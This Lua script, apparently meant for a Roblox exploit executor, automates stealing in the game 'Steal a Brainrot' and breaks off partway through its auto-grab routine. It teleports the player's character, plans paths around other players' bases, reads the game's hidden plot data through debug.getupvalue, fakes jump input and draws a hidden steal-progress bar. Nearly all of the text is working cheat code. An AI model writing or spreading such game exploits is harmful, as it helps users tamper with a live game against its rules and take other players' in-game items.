--[[
	Aurora Flash TP (Steal a Brainrot) : version executable
]]

if not game:IsLoaded() then
	game.Loaded:Wait()
end

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local PhysicsService = game:GetService("PhysicsService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Workspace = workspace
local LocalPlayer = Players.LocalPlayer

local function unpackn(t) return table.unpack(t, 1, t.n) end
local function setmulti(t, offset, ...)
	local values = table.pack(...)
	table.move(values, 1, values.n, offset + 1, t)
end

local WEAK = {__mode = "k"}
local function newRay()
	local p = RaycastParams.new()
	p.FilterType = Enum.RaycastFilterType.Exclude
	p.RespectCanCollide = true
	p.IgnoreWater = true
	return p
end
local function newOverlap()
	local p = OverlapParams.new()
	p.FilterType = Enum.RaycastFilterType.Exclude
	p.RespectCanCollide = true
	return p
end

-- Etat partage par toutes les fonctions (les anciens "upN")
local S = {
	Running = true,
	HUB_KEY = "AuroraFlashTP",
	LOG_FILE = "aurora_flash_log.txt",
	LastFail = "none",
	Connections = {},
	Settings = {BlockAt = 0.9, RagdollTech = false, Mode = "Normal", Speed = 80},
	Skin = {Theme = nil, Version = 0, Alpha = 0, Fonts = nil},
	Boot = {Booted = false},
	Data = {},
	Jump = {Down = false},

	-- Vol automatique
	Grab = {Name = "", Status = "", Enabled = false, Active = false, Started = 0, GummyRemaining = 0, RagdollRemaining = 0},
	Session = nil,
	BusyPrompts = {},
	PromptCache = setmetatable({}, WEAK),
	RagdollTech = {Busy = false, ReadyAt = 0},
	GummyUntil = 0,
	WasBlocked = false,
	STEAL_RANGE = 10, -- portee du prompt dans le jeu
	HOLD_TIME = 1.3, -- duree affichee par la barre d'origine
	GRAB_WINDOW = 3,
	GRAB_RESERVE = 0.15,

	-- Bases
	PlotCache = setmetatable({}, WEAK),
	StairsCache = setmetatable({}, WEAK),
	FLOOR_HEIGHT = 18,
	FLOOR_GROUP = 4,
	PODIUM_LIFT = 0,
	PAD_RADIUS = 3,
	FootDirections = {Vector3.new(1, 0, 0), Vector3.new(-1, 0, 0), Vector3.new(0, 0, 1), Vector3.new(0, 0, -1)},

	-- Trajet
	RayParams = newRay(),
	Overlap = newOverlap(),
	Kiosks = {},
	CROWD_MARGIN = 0.5,
	PLOT_MARGIN = 1,
	KIOSK_SLACK = 1,
	BODY_MARGIN = 0.05,
	BODY_WIDTH = 2.4,
	THETA_MARGIN = 0.5,
	BLOCKED_PAD = 2,
	WALK_TIMEOUT = 20,
	Vis = {Pad = 0.75, MaxNodes = 400, MaxChecks = 3000},
	Theta = {Overlap = newOverlap(), Blocked = {}},
	Route = {Stats = {Plans = 0, NoRoute = 0, Fallback = 0, Replans = 0, MidStops = 0, Obstructed = 0, Time = 0}},
	CarpetNames = {"Flying Carpet", "Witch's Broom", "Santa's Sleigh", "Cupid's Wings", "Waverider"},

	-- Flash
	MAX_TARGETS = 3,
	MAX_STANDS = 4,
	StandMode = {Nearest = true},
	StandData = {},
	TOOL_TIMEOUT = 25,
	BLOCK_TIMEOUT = 6,
	EQUIP_TIMEOUT = 1,
	SETTLE_TIME = 0.35,
	FIRE_TIMEOUT = 4,
	REFIRE_DELAY = 0.25,
	STAND_TOLERANCE = 1,
	LOOK_DOT = 0.9995,
	SNAP_STEP = 0.5,
	LEG_INSET = 0.2,
	LEG_CLEARANCE = 0.4,
	CEILING_GAP = 0.1,
	RISE_STALL = 0.5,
	RISE_SPEED = 60,
	RigConnections = {},
}
S.Log = function(...) S.DebugLog(...) end

function S.Vis_IsClear(arg, arg2, arg3)
	for key, item in arg3 do
		if item.Root.Parent then
			if S.Crowd.Gap(arg, arg2, item.Root.Position) < item.Reach then
				return false, item.Model
			end
		end
	end
	return true
end

function S.HoldJump(arg)
	if S.Jump.Down == arg then
		return
	end
	S.Jump.Down = arg
	S.Jump.Input = S.Jump.Input or Instance.new("VirtualInputManager")
	pcall(S.Jump.Input.SendKeyEvent, S.Jump.Input, arg, Enum.KeyCode.Space, false, game)
end

function S.GetFloorBand(arg, arg2)
	local v1 = #arg2
	for i = v1, 1, -1 do
		if arg >= arg2[i] then
			local v2, v3 = arg2[i + 1], arg2[i]
			local v4 = v2 or (arg2[i] + S.FLOOR_HEIGHT)
			return v3, v4, i
		end
	end
	v1, arg = arg2[1], arg2[2] or (arg2[1] + S.FLOOR_HEIGHT)
	return v1, arg, 1
end

function S.Crowd_Snapshot(arg, arg2)
	local list, others = {}, S.Crowd.Others
	for key, item in others(arg) do
		key = item:FindFirstChild("HumanoidRootPart") or item.PrimaryPart
		if key then
			if key:IsA("BasePart") then
				local boundingBox, pos = item:GetBoundingBox()
				local minVal, v1, tbl = math.min(math.max(pos.X, pos.Z) * 0.5, 4), #list + 1, {Model = item, Root = key}
				tbl.Reach, list[v1] = (minVal + arg2) + S.CROWD_MARGIN, tbl
			end
		end
	end
	return list
end

function S.GetPlotControllerData()
	local list, plotController = {}, S.Data.PlotController
	if plotController then
		if type(debug) ~= "table" then
			return list
		elseif type(debug.getupvalue) ~= "function" then
			return list
		end
	else
		return list
	end
	local plotsRoot = S.Data.PlotsRoot
	if (type(plotsRoot) ~= "table") or (next(plotsRoot) == nil) then
		local function v1(arg)
			if type(arg) ~= "table" then
				return false
			end
			local v2 = 0
			for key, item in next, arg do
				if type(item) ~= "table" then
					return false
				elseif rawget(item, "Channel") == nil then
					return false
				end
				v2 += 1
				if v2 >= 2 then
					break
				end
			end
			return v2 > 0
		end
		local v3 = function(callback, index)
			if type(callback) ~= "function" then
				return nil
			end
			local ok, name, value = pcall(debug.getupvalue, callback, index)
			if not ok then
				return nil
			end
			-- selon l'executeur : (valeur) ou (nom, valeur)
			return if value ~= nil then value else name
		end
		local v4 = v3(rawget(plotController, "GetPlots"), 1)
		plotsRoot = if v1(v4) then v4 else nil
		if plotsRoot then
		else
			for i = 1, 24, 1 do
				v4 = v3(rawget(plotController, "Start"), i)
				if v1(v4) then
					plotsRoot = v4
					break
				end
			end
		end
		S.Data.PlotsRoot = plotsRoot
	else
	end
	if type(plotsRoot) ~= "table" then
		return list
	end
	for key2, item2 in next, plotsRoot do
		plotController = (type(item2) == "table") and rawget(item2, "Channel")
		item2 = (type(plotController) == "table") and rawget(plotController, "CacheTable")
		if type(item2) == "table" then
			list[tostring(key2)] = item2
		end
	end
	return list
end

function S.IsSpotFree(arg, part)
	local v1 = Workspace:GetPartBoundsInBox(CFrame.new(arg + part.Offset), part.Size, S.Overlap)[1]
	return v1 == nil, v1
end

function S.FollowWaypoints(arg, root, humanoid, arg2, arg3, arg4)
	local function v1()
		local v2 = (((S.Running and (LocalPlayer.Character == arg)) and (root.Parent ~= nil)) and (humanoid.Health > 0)) and (os.clock() < arg4)
		return v2
	end
	S.RepairRig(arg)
	S.FindCarpetTool(true)
	local v3 = 2
	while (v3 <= #arg2) and (v1()) do
		local v4 = S.SkipWaypoints(root, arg2, v3)
		local v5, now = arg2[v4], os.clock()
		while v1() do
			local pos = (v5 - root.Position) * Vector3.new(1, 0, 1)
			if pos.Magnitude < 6 then
				break
			elseif (os.clock() - now) > 6 then
				break
			end
			local unit = pos.Unit
			root.AssemblyLinearVelocity = Vector3.new(unit.X * arg3, root.AssemblyLinearVelocity.Y, unit.Z * arg3)
			task.wait()
		end
		if not (v1()) then
			return false
		end
		root.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
		root.CFrame = CFrame.new(v5)
		S.FindCarpetTool(true)
		v3 = v4 + 1
	end
	return v3 > #arg2
end

function S.RebuildKiosks()
	local list = {}
	local character = LocalPlayer.Character
	local primaryPart = character and character.PrimaryPart
	list[1] = primaryPart
	if not list[1] then
		return
	end
	table.clear(S.Kiosks)
	local part, tbl = S.GetCharacterBox(character, list[1]), {
		"Shop",
		"RobuxShop",
		"CraftingMachine",
		"CrystalSpinWheel",
		"TradePlazaPortal",
	}
	for key, item in tbl do
		character = Workspace:FindFirstChild(item)
		if character then
			if character:IsA("Model") then
				item, key = character:GetBoundingBox()
				local pos, localPoint = key + Vector3.new(6 + part.Size.X, 20, 6 + part.Size.Z), item:PointToObjectSpace(list[1].Position)
				if (math.abs(localPoint.X) > (pos.X * 0.5)) or (math.abs(localPoint.Z) > (pos.Z * 0.5)) then
					S.Kiosks[#S.Kiosks + 1] = {Frame = item, Size = pos}
				end
			end
		end
	end
	tbl = {{Vector3.new(-450.3, -12, 29.1), Vector3.new(-369.8, 13, 111)}}
	for key2, item2 in tbl do
		key2, character = CFrame.new((item2[1] + item2[2]) * 0.5), (item2[2] - item2[1]) + Vector3.new(6 + part.Size.X, 20, 6 + part.Size.Z)
		item2 = key2:PointToObjectSpace(list[1].Position)
		if (math.abs(item2.X) > (character.X * 0.5)) or (math.abs(item2.Z) > (character.Z * 0.5)) then
			S.Kiosks[#S.Kiosks + 1] = {Frame = key2, Size = character}
		end
	end
	local v1, vec, plots = function(frame, size)
		local point = frame:PointToObjectSpace(list[1].Position)
		if math.abs(point.X) > size.X * 0.5 or math.abs(point.Z) > size.Z * 0.5 then
			S.Kiosks[#S.Kiosks + 1] = {Frame = frame, Size = size}
		end
	end, Vector3.new(2 + part.Size.X, 20, 2 + part.Size.Z), Workspace:FindFirstChild("Plots")
	character = (plots and plots:GetChildren()) or {}
	for key3, item3 in character do
		if item3:IsA("Model") then
			if not (item3:FindFirstChild("AnimalPodiums")) then
				continue
			end
		else
			continue
		end
		tbl = item3:FindFirstChild("StealHitbox")
		if tbl and (tbl:IsA("BasePart")) then
			v1(tbl.CFrame, tbl.Size + Vector3.new(1, 20, 1))
		else
			plots, key3 = S.Plot.Footprint(item3)
			v1(plots, key3 + Vector3.new((S.PLOT_MARGIN * 2) + part.Size.X, 20, (S.PLOT_MARGIN * 2) + part.Size.Z))
		end
		key3 = item3:FindFirstChild("Slope")
		if key3 then
			if key3:IsA("BasePart") then
				v1(key3.CFrame, key3.Size + vec)
			end
		end
		for key4, item4 in S.Plot.Stairs(item3) do
			v1(item4.Frame, item4.Size + vec)
		end
	end
end

function S.Vis_Plan(position, arg, part, arg2, arg3)
	local now, v1 = os.clock(), position.Y
	local v2, tbl, list, list2, v3, v4 = (part.Size.X * 0.5) + S.Vis.Pad, {position, arg}, {}, {}, 0, false
	local function v5(pos, pos2)
		return math.sqrt(((pos.X - pos2.X) ^ 2) + ((pos.Z - pos2.Z) ^ 2))
	end
	local function v6(pos3)
		local hit = Workspace:Raycast(Vector3.new(pos3.X, v1 + 3, pos3.Z), Vector3.new(0, -10, 0), S.RayParams)
		return if hit then if hit.Normal.Y >= 0.65 then hit else nil else nil
	end
	local function v7(pos4)
		if #tbl >= S.Vis.MaxNodes then
			v4 = true
			return
		end
		for key, item in tbl do
			if v5(item, pos4) < 1 then
				return
			end
		end
		local part2 = v6(pos4)
		if part2 then
			if S.IsInsideKiosk(pos4) then
				return
			end
		else
			return
		end
		local vec = Vector3.new(pos4.X, part2.Position.Y + arg2, pos4.Z)
		if not (S.IsSpotFree(vec, part)) then
			return
		end
		tbl[#tbl + 1] = vec
	end
	local function v8(pos5, tbl2, pos6)
		local v9, vec2 = pos6 or v2, Vector3.new(pos5.X, v1, pos5.Z)
		local unit, unit2, v10, v11
		if math.abs(pos5.UpVector.Y) > 0.98 then
			unit, unit2 = Vector3.new(pos5.RightVector.X, 0, pos5.RightVector.Z).Unit, Vector3.new(pos5.LookVector.X, 0, pos5.LookVector.Z).Unit
			v10, v11 = tbl2.X * 0.5, tbl2.Z * 0.5
		else
			pos6 = tbl2 * 0.5
			unit, unit2, v10 = Vector3.new(1, 0, 0), Vector3.new(0, 0, 1), ((math.abs(pos5.RightVector.X) * pos6.X) + (math.abs(pos5.UpVector.X) * pos6.Y)) + (math.abs(pos5.LookVector.X) * pos6.Z)
			v11 = ((math.abs(pos5.RightVector.Z) * pos6.X) + (math.abs(pos5.UpVector.Z) * pos6.Y)) + (math.abs(pos5.LookVector.Z) * pos6.Z)
		end
		tbl2 = {-1, 1}
		for key2, item2 in tbl2 do
			key2 = {-1, 1}
			for key3, item3 in key2 do
				v7((vec2 + (unit * (item2 * (v10 + v9)))) + (unit2 * (item3 * (v11 + v9))))
			end
		end
	end
	local function v12(part3)
		if part3 then
			if not (list[part3]) then
				list[part3] = true
				v8(part3.CFrame, part3.Size)
			end
		end
	end
	for key4, item4 in S.Kiosks do
		v8(item4.Frame, item4.Size, 0.6 - S.KIOSK_SLACK)
	end
	for key5, item5 in S.Theta.Blocked do
		if item5.Parent then
			v12(item5)
		end
	end
	for key6, item6 in arg3 do
		if item6.Root.Parent then
			position, key6 = item6.Root.Position, ((item6.Reach + S.Vis.Pad) + 0.5) / 0.9238795325112867
			for i = 0, 7, 1 do
				local v13 = ((i * 3.141592653589793) / 4) + 0.39269908169872414
				v7(Vector3.new(position.X + (math.cos(v13) * key6), v1, position.Z + (math.sin(v13) * key6)))
			end
		end
	end
	local function v14(arg4, arg5)
		local v15 = (arg4 * 4096) + arg5
		local vec3 = list2[v15]
		if vec3 ~= nil then
			return not vec3
		end
		v3 += 1
		vec3 = v3
		if vec3 > S.Vis.MaxChecks then
			v4 = true
			return false
		end
		local pos7, clear = tbl[arg4], tbl[arg5]
		vec3 = Vector3.new(clear.X, pos7.Y, clear.Z)
		clear, arg4 = S.PathAvoidsKiosks(pos7, vec3) and S.Crowd.Clear(pos7, vec3, arg3)
		if clear then
			clear, arg4 = S.CheckPathLastThreeStuds(pos7, vec3, part, arg5 == 2)
		else
		end
		list2[v15] = not clear
		if not clear then
			v12(arg4)
		end
		return clear
	end
	local tbl3, list3, list4, tbl4 = {[1] = 0}, {}, {}, {[1] = true}
	local function tbl5()
		local v16, v17 = 1 / 0
		for v18 in tbl4 do
			local v19 = tbl3[v18] + v5(tbl[v18], tbl[2])
			if v19 < v16 then
				v16, v17 = v19, v18
			else
			end
		end
		return v17
	end
	local function list5(arg6)
		local v20, v21 = 1 / 0
		for v22 in list4 do
			if list2[(v22 * 4096) + arg6] ~= true then
				local v23 = tbl3[v22] + v5(tbl[v22], tbl[arg6])
				if v23 < v20 then
					v20, v21 = v23, v22
				else
				end
			else
			end
		end
		if v21 then
			tbl3[arg6] = v20
			list3[arg6] = v21
			tbl4[arg6] = true
		else
			tbl3[arg6] = nil
			list3[arg6] = nil
			tbl4[arg6] = nil
		end
	end
	position = false
	while true do
		local v24 = not v4
		if not v24 then
			break
		end
		v24 = tbl5()
		if not v24 then
			break
		end
		tbl4[v24] = nil
		if v24 ~= 1 then
			local v25 = #tbl
			if not (v14(list3[v24], v24)) then
				list5(v24)
				for i2 = v25 + 1, #tbl, 1 do
					list5(i2)
				end
				continue
			end
		end
		list4[v24] = true
		if v24 == 2 then
			position = true
			break
		end
		for i3 = 1, #tbl, 1 do
			if not (list4[i3]) then
				local v26 = tbl3[v24] + v5(tbl[v24], tbl[i3])
				if tbl3[i3] then
					if v26 < (tbl3[i3] - 1e-06) then
						tbl3[i3] = v26
						list3[i3] = v24
						tbl4[i3] = true
					end
				else
					tbl3[i3] = v26
					list3[i3] = v24
					tbl4[i3] = true
				end
			end
		end
	end
	if not position then
		S.Log("Vis: no route", "nodes=" .. #tbl, "checks=" .. v3, "stopped=" .. tostring(v4), "took=" .. string.format("%.3f", os.clock() - now))
		return nil
	end
	tbl5, position = {2}, 2
	while position ~= 1 do
		position = list3[position]
		table.insert(tbl5, 1, position)
	end
	list5 = {}
	v4 = false
	position = 1
	while position < #tbl5 do
		local v27 = position + 1
		for i4 = #tbl5, position + 2, -1 do
			if v14(tbl5[position], tbl5[i4]) then
				v27 = i4
				break
			end
		end
		list5[#list5 + 1] = tbl5[v27]
		position = v27
	end
	position = {}
	for key7, item7 in list5 do
		v14, tbl5 = #position + 1, if key7 == #list5 then arg else tbl[item7]
		position[v14] = tbl5
	end
	S.Log("Vis: route", "waypoints=" .. #position, "nodes=" .. #tbl, "checks=" .. v3, "took=" .. string.format("%.3f", os.clock() - now))
	return position
end

function S.CreateStealBar(inst)
	local list = {}
	local UserInputService, tbl, v1 = game:GetService("UserInputService"), {Bold = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold)}, function()
		return S.Skin.Theme or {
			Card = Color3.fromRGB(24, 18, 33),
			Field = Color3.fromRGB(35, 26, 48),
			Line = Color3.fromRGB(58, 42, 78),
			Text = Color3.fromRGB(250, 240, 235),
			Sub = Color3.fromRGB(196, 170, 200),
			Faint = Color3.fromRGB(130, 110, 140),
			Accent = Color3.fromRGB(255, 106, 19),
			Accent2 = Color3.fromRGB(139, 92, 246),
		}
	end
	list[1] = function(arg, arg2)
		local v2 = Instance.new(arg)
		for key, item in pairs(arg2) do
			v2[key] = item
		end
		return v2
	end
	local v3, v4, playerGui = function(gui, radius)
		return list[1]("UICorner", {CornerRadius = UDim.new(0, radius), Parent = gui})
	end, function(signal, callback)
		local connection = signal:Connect(callback)
		S.Connections[#S.Connections + 1] = connection
		return connection
	end
	if type(gethui) == "function" then
		local ok, result = pcall(gethui)
		playerGui = if ok then if typeof(result) == "Instance" then result else playerGui else playerGui
	else
	end
	playerGui = (playerGui or LocalPlayer:FindFirstChildOfClass("PlayerGui")) or LocalPlayer:WaitForChild("PlayerGui")
	local inst2 = list[1]("ScreenGui", {
		Name = "FlashAutoStealBar",
		ResetOnSpawn = false,
		IgnoreGuiInset = true,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
		DisplayOrder = 100,
		Parent = playerGui,
	})
	local label = v1()
	local v5 = list[1]("Frame", {
		Name = "StealBar",
		AnchorPoint = Vector2.new(0.5, 1),
		Position = UDim2.new(0.5, 0, 0.78, 0),
		Size = UDim2.fromOffset(240, 34),
		BackgroundColor3 = label.Card,
		BorderSizePixel = 0,
		Active = true,
		Visible = false,
		Parent = inst2,
	})
	list[3] = v5
	v3(list[3], 8)
	local v6 = list[1]("UIStroke", {Thickness = 1.2, Color = label.Line, ApplyStrokeMode = Enum.ApplyStrokeMode.Border, Parent = list[3]})
	local label2 = list[1]("TextLabel", {
		Name = "Title",
		BackgroundTransparency = 1,
		Position = UDim2.new(0, 10, 0, 0),
		Size = UDim2.new(1, -20, 0, 18),
		FontFace = tbl.Bold,
		Text = "",
		TextColor3 = label.Text,
		TextSize = 12,
		TextXAlignment = Enum.TextXAlignment.Left,
		Parent = list[3],
	})
	local gui = list[1]("Frame", {
		Name = "Track",
		Position = UDim2.new(0, 10, 1, -11),
		Size = UDim2.new(1, -20, 0, 5),
		BackgroundColor3 = label.Field,
		BorderSizePixel = 0,
		Parent = list[3],
	})
	v3(gui, 3)
	local part = list[1]("Frame", {
		Name = "Fill",
		Size = UDim2.fromScale(0, 1),
		BackgroundColor3 = Color3.new(1, 1, 1),
		BorderSizePixel = 0,
		ZIndex = 3,
		Parent = gui,
	})
	v3(part, 3)
	local v7 = list[1]("UIGradient", {Rotation = 0, Parent = part})
	local label3 = list[1]("TextLabel", {
		Name = "Min",
		BackgroundTransparency = 1,
		AnchorPoint = Vector2.new(1, 1),
		Size = UDim2.new(0, 92, 0, 14),
		Position = UDim2.new(1, 0, 0, -3),
		FontFace = tbl.Bold,
		Text = "0%",
		TextColor3 = label.Text,
		TextSize = 13,
		TextXAlignment = Enum.TextXAlignment.Right,
		ZIndex = 5,
		Parent = gui,
	})
	local v8, list2 = list[1]("TextButton", {
		Name = "ResizeGrip",
		AnchorPoint = Vector2.new(1, 1),
		Position = UDim2.new(1, -3, 1, -3),
		Size = UDim2.fromOffset(14, 14),
		BackgroundTransparency = 1,
		Text = "",
		ZIndex = 6,
		Parent = list[3],
	}), {}
	list[12] = v8
	local v9, v10 = list[1]("Frame", {
		AnchorPoint = Vector2.new(1, 1),
		Position = UDim2.fromScale(1, 1),
		Size = UDim2.fromOffset(10, 2),
		BorderSizePixel = 0,
		ZIndex = 6,
		Parent = list[12],
	}), list[1]("Frame", {
		AnchorPoint = Vector2.new(1, 1),
		Position = UDim2.fromScale(1, 1),
		Size = UDim2.fromOffset(2, 10),
		BorderSizePixel = 0,
		ZIndex = 6,
		Parent = list[12],
	})
	setmulti(list2, 0, v9, v10)
	for key2, item2 in list2 do
		v3(item2, 1)
	end
	local tbl2 = {Version = -1}
	local function v11()
		label = v1()
		local gui2 = list[3]
		gui2.BackgroundColor3 = label.Card
		gui2 = list[3]
		gui2.BackgroundTransparency = math.clamp(tonumber(S.Skin.Alpha) or 0, 0, 0.95)
		v6.Color = label.Line or label.Field
		gui.BackgroundColor3 = label.Field
		v7.Color = ColorSequence.new(label.Accent, label.Accent2 or label.Accent)
		label2.TextColor3 = label.Text
		label3.TextColor3 = label.Text
		for key3, item3 in list2 do
			item3.BackgroundColor3 = label.Sub or label.Faint
		end
		if S.Skin.Fonts then
			label2.FontFace = S.Skin.Fonts.Bold
			label3.FontFace = S.Skin.Fonts.Bold
		end
	end
	local function v12(arg3, arg4, arg5)
		if label2.Text ~= arg3 then
			label2.Text = arg3
		end
		if label3.Text ~= arg4 then
			label3.Text = arg4
		end
		part.Size = UDim2.fromScale(arg5, 1)
	end
	local v13, v14, v15, v16, v17, v18, v19, v20 = true
	list[14] = v13
	list[5] = v14
	list[6] = v15
	list[7] = v16
	list[8] = v17
	list[9] = v18
	list[10] = v19
	list[11] = v20
	list[2] = function()
		local v21 = (S.Running and list[14]) and (inst2.Parent ~= nil)
		return v21
	end
	local v22 = function(input)
		return input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch
	end
	list[4] = v22
	local v23 = function(input, resize)
		if not list[2]() or not list[4](input) or list[5] then
			return
		end
		local bar = list[3]
		list[5], list[6], list[7] = input, resize, input.Position
		list[8], list[9], list[10] = bar.Position, bar.AbsoluteSize, bar.AbsolutePosition
		list[11] = nil
	end
	list[13] = v23
	v4(list[3].InputBegan, function(input)
		if not list[4](input) then
			return
		end
		local grip = list[12]
		local corner, point = grip.AbsolutePosition, input.Position
		if point.X >= corner.X and point.Y >= corner.Y then
			return
		end
		list[13](input, false)
	end)
	v4(list[12].InputBegan, function(input)
		list[13](input, true)
	end)
	local function v24(input)
		local pos = list[2]
		if pos() then
			if list[5] then
				local v25 = list[3]
				if not (v25.Visible) then
					return
				end
			else
				return
			end
		else
			return
		end
		if list[5].UserInputType == Enum.UserInputType.Touch then
			if input ~= list[5] then
				return
			end
		elseif input.UserInputType ~= Enum.UserInputType.MouseMovement then
			return
		end
		pos = input.Position - list[7]
		if list[6] then
			input = list[3]
			input.Size = UDim2.fromOffset(math.floor(math.clamp(list[9].X + pos.X, 140, 4000)), math.floor(math.clamp(list[9].Y + pos.Y, 28, 400)))
		else
			local currentCamera = Workspace.CurrentCamera
			local viewportSize = (currentCamera and currentCamera.ViewportSize) or inst2.AbsoluteSize
			local clamped, clamped2 = math.clamp(list[10].X + pos.X, 0, math.max(0, viewportSize.X - list[9].X)), math.clamp(list[10].Y + pos.Y, 0, math.max(0, viewportSize.Y - list[9].Y))
			list[11] = UDim2.new(list[8].X.Scale, (list[8].X.Offset + clamped) - list[10].X, list[8].Y.Scale, (list[8].Y.Offset + clamped2) - list[10].Y)
		end
	end
	v4(UserInputService.InputChanged, v24)
	v4(UserInputService.InputEnded, function(input2)
		if input2 ~= list[5] then
			return
		end
		if input2.UserInputType == Enum.UserInputType.Touch then
			v24(input2)
		end
		list[5], list[6] = nil, false
	end)
	v4(inst2.Destroying, function()
		list[14], list[5], list[11] = false, nil, nil
	end)
	local function v26()
		if S.Skin.Version ~= tbl2.Version then
			tbl2.Version = S.Skin.Version
			v11()
		end
		local maxVal = list[3]
		maxVal.Visible = (inst.Active or inst.Enabled) or (((inst.Status ~= "") and (inst.Status ~= "Idle")) and (inst.Status ~= "Stopped"))
		maxVal = list[3]
		if not (maxVal.Visible) then
			list[5], list[11] = nil, nil
			return
		end
		if inst.Active then
			maxVal = math.max(0, os.clock() - inst.Started)
			v12("Stealing  " .. inst.Name, string.format("%.2fs", maxVal), math.clamp(maxVal / 1.3, 0, 1))
		else
			local status = inst.Status
			v12("Auto Steal", if status == "" then "Waiting for target" else if status == "Idle" then "Waiting for target" else status, 0)
		end
		local gummyRemaining, character = inst.GummyRemaining, LocalPlayer.Character
		maxVal = character and (character:FindFirstChildOfClass("Humanoid"))
		local state, ragdollRemaining = maxVal and (maxVal:GetState()), inst.RagdollRemaining
		if (LocalPlayer:GetAttribute("BlockTools") == true) or (gummyRemaining > 0) then
			label3.Text = if gummyRemaining > 0 then string.format("Gummy blocked  ~%.1fs", gummyRemaining) else "Gummy blocked"
		elseif ((((ragdollRemaining > 0) or (LocalPlayer:GetAttribute("Ragdoll") == true)) or (state == Enum.HumanoidStateType.Physics)) or (state == Enum.HumanoidStateType.Ragdoll)) or (state == Enum.HumanoidStateType.FallingDown) then
			label3.Text = if ragdollRemaining > 0 then string.format("Ragdolled  %.1fs", ragdollRemaining) else "Ragdolled"
		end
	end
	v26()
	v4(RunService.RenderStepped, function(arg6)
		local part2 = list[2]
		if not (part2()) then
			return
		end
		v26()
		part2 = list[3]
		if not (part2.Visible) then
			return
		end
		if list[11] then
			part2 = list[3]
			local lerp = part2.Position:Lerp(list[11], 1 - math.exp(-28 * arg6))
			if math.abs(lerp.X.Offset - list[11].X.Offset) < 0.25 then
				if math.abs(lerp.Y.Offset - list[11].Y.Offset) < 0.25 then
					local part3 = list[3]
					part3.Position = list[11]
					list[11] = nil
				else
					local part4 = list[3]
					part4.Position = lerp
				end
			else
				local part5 = list[3]
				part5.Position = lerp
			end
		end
	end)
	return inst2
end

function S.RestoreHumanoid()
	for key, item in S.RigConnections do
		pcall(item.Disconnect, item)
	end
	table.clear(S.RigConnections)
	if S.RigHumanoid then
		pcall(S.RigHumanoid.SetStateEnabled, S.RigHumanoid, Enum.HumanoidStateType.Dead, true)
		S.RigHumanoid.BreakJointsOnDeath = S.RigBreakJoints
		S.RigHumanoid = nil
	end
end

function S.GetPlotBounds(inst)
	local mainRoot = inst:FindFirstChild("MainRoot")
	if mainRoot then
		if not (mainRoot:IsA("BasePart")) then
			return inst:GetBoundingBox()
		end
	else
		return inst:GetBoundingBox()
	end
	local cFrame, skin, vec = mainRoot.CFrame, inst:FindFirstChild("Skin"), Vector3.new(1 / 0, 1 / 0, 1 / 0)
	mainRoot = -vec
	for key, item in inst:GetDescendants() do
		if item:IsA("BasePart") then
			if skin and (item:IsDescendantOf(skin)) then
			else
				key = cFrame:ToObjectSpace(item.CFrame)
				if math.abs(key.X) <= 45 then
					if math.abs(key.Z) <= 45 then
						local pos, rightVector, upVector, lookVector = item.Size * 0.5, key.RightVector, key.UpVector, key.LookVector
						local vec2 = Vector3.new(((math.abs(rightVector.X) * pos.X) + (math.abs(upVector.X) * pos.Y)) + (math.abs(lookVector.X) * pos.Z), ((math.abs(rightVector.Y) * pos.X) + (math.abs(upVector.Y) * pos.Y)) + (math.abs(lookVector.Y) * pos.Z), ((math.abs(rightVector.Z) * pos.X) + (math.abs(upVector.Z) * pos.Y)) + (math.abs(lookVector.Z) * pos.Z))
						lookVector, upVector = vec:Min(key.Position - vec2), mainRoot:Max(key.Position + vec2)
						vec, mainRoot = lookVector, upVector
					else
					end
				else
				end
			end
		else
		end
	end
	if vec.X == (1 / 0) then
		return inst:GetBoundingBox()
	end
	return cFrame * CFrame.new((vec + mainRoot) * 0.5), mainRoot - vec
end

function S.AirSnapToPodium(target)
	local character = LocalPlayer.Character
	local primaryPart, humanoid = character and character.PrimaryPart, character and (character:FindFirstChildWhichIsA("Humanoid"))
	if primaryPart then
		if humanoid then
			if not (target.Model.Parent) then
				return false
			end
		else
			return false
		end
	else
		return false
	end
	S.SetCharacterFilter(character, primaryPart)
	local v1, v2, position = S.GetCharacterBox(character, primaryPart), humanoid.HipHeight + (primaryPart.Size.Y * 0.5), primaryPart.Position
	character = Vector3.new(target.Podium.X, position.Y, target.Podium.Z)
	humanoid = (character - position).Magnitude
	local ceiled = math.ceil(humanoid / S.SNAP_STEP)
	for i = 0, ceiled, 1 do
		local lerp = character:Lerp(position, math.min(1, (i * S.SNAP_STEP) / math.max(humanoid, 0.001)))
		if S.IsSpotFree(lerp, v1) then
			local hit = Workspace:Raycast(lerp, Vector3.new(0, -(v2 + 6), 0), S.RayParams)
			if hit then
				if hit.Normal.Y >= 0.95 then
					if hit.Instance:IsDescendantOf(target.Model) then
						if math.abs(hit.Position.Y - target.Low) <= 1.5 then
							primaryPart.CFrame = CFrame.new(lerp) * primaryPart.CFrame.Rotation
							S.Log("AirSnap to podium", lerp, "step=" .. i, "span=" .. humanoid)
							return true
						end
					end
				end
			end
		end
	end
	return false
end

function S.AutoGrab_Attempt(arg)
	local list = {}
	list[3] = arg
	local target = list[3].Target
	list[2] = target
	local character = list[3].Character
	list[9] = character
	local part = S.HasStealPrompt(list[2])
	if not (part) then
		return false, "Waiting for steal prompt"
	end
	local v1, v2 = S.GetPromptCallbacks(part)
	if not v1 then
		return false, v2
	end
	if S.BusyPrompts[part] then
		return false, "Prompt busy"
	end
	list[3].Prompt = part
	S.BusyPrompts[part] = true
	local v3 = part
	list[1] = v3
	local v4, v5 = tick(), S.STEAL_RANGE
	list[8] = v4
	list[7] = v5
	local v6 = list[3].Snapped == true
	list[4] = v6
	list[3].Snapped = false
	local v7, v8 = false
	list[11] = v7
	list[5] = v8
	local v9 = 0
	list[10] = v9
	S.Grab.Name = ((part.ObjectText ~= "") and part.ObjectText) or list[2].Name
	S.Grab.Started = os.clock()
	S.Grab.Active = true
	S.Grab.Status = "Holding"
	S.Log("AutoGrab attempt", S.Grab.Name, "holdDuration=" .. tostring(part.HoldDuration), "readyAtStart=" .. tostring(list[4]))
	local v10 = function()
		local root, position = S.GetMyRoot(), S.GetPromptPosition(list[1])
		return if root and position then (root.Position - position).Magnitude else math.huge
	end
	list[6] = v10
	local v11, v12 = function()
		local wanted, prompt = list[2], list[1]
